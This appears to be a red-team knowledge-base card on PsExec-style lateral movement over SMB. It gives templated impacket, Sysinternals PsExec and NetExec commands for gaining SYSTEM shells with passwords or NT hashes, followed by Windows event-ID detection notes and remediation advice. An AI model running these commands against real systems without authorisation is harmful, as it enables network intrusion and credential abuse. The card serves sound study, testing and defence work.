---
id: LM-PSEXEC-SMB
title: "PsExec / SMB Service Execution (impacket)"
category: lateral-movement
attack: ["T1021.002", "T1569.002"]
platforms: ["windows", "ad"]
tags: ["smb", "impacket", "psexec", "service", "admin-shares"]
tools: ["impacket", "sysinternals-psexec", "netexec"]
risk: high
---
# PsExec / SMB Service Execution (impacket)

> **ATT&CK:** T1021.002, T1569.002 · **Category:** Lateral Movement · **Platforms:** windows, ad · **OPSEC risk:** high

## Overview

PsExec-style execution copies a binary to an administrative share (ADMIN$/C$) and runs it by creating and starting a Windows service on the target, yielding a SYSTEM-level remote shell over SMB (445). Impacket's psexec.py/smbexec.py are the red-team staples; Sysinternals PsExec is the admin original. You use it when you hold local-admin credentials or an NT hash for the target and want a reliable interactive foothold. It is powerful but one of the noisiest lateral-movement options.

## Commands

```bash
# Upload a service binary to ADMIN$, register a service, and get a SYSTEM shell via a named pipe.
impacket-psexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
# Same flow using an NT hash instead of a password (Pass-the-Hash).
impacket-psexec -hashes :<HASH> <DOMAIN>/<USER>@<TARGET>
# Semi-interactive variant: no binary dropped to ADMIN$; each command runs via a temporary service and output is read from a file (lower artifact footprint).
impacket-smbexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
# Sysinternals PsExec; -s runs as SYSTEM, -accepteula suppresses the EULA prompt.
psexec.exe \\<TARGET> -u <DOMAIN>\<USER> -p <PASSWORD> -s -accepteula cmd.exe
# One-shot command execution via NetExec's smbexec method, no interactive shell needed.
netexec smb <TARGET> -u <USER> -p '<PASSWORD>' --exec-method smbexec -x "whoami"
```

## Detection & OPSEC

Very loud. Service creation is the signature artifact — System log Event ID 7045 (a new service was installed) and Security Event 4697 (if service-install auditing is enabled), typically with a randomly named service running cmd.exe/%COMSPEC%. Expect 4624 logon type 3 (network) for the SMB auth, 5140/5145 for ADMIN$/C$ share and named-pipe access (e.g. \\PIPE\\svcctl and PsExec's own pipe), and 4688 process creation showing services.exe spawning cmd.exe or a dropped .exe. EDR flags the write-to-ADMIN$-then-service-start sequence as classic PsExec behavior. smbexec avoids the dropped binary but still creates a per-command service, generating repeated 7045 events.

## Remediation

Monitor and alert on 7045/4697 service installs, especially services whose image path is cmd.exe, PowerShell, or a path under Windows\Temp or an SMB share. Restrict and audit access to administrative shares (consider disabling ADMIN$/C$ where operationally feasible, or block via host firewall between endpoints). Enforce LAPS and a tiered-admin model so a single local-admin credential cannot run services fleet-wide. Enable process-creation auditing (4688) with command-line logging, deploy EDR with PsExec/named-pipe detections, and segment the network so SMB (445) is not permitted workstation-to-workstation.

## References

- https://attack.mitre.org/techniques/T1021/002/
- https://github.com/fortra/impacket
- https://learn.microsoft.com/en-us/sysinternals/downloads/psexec

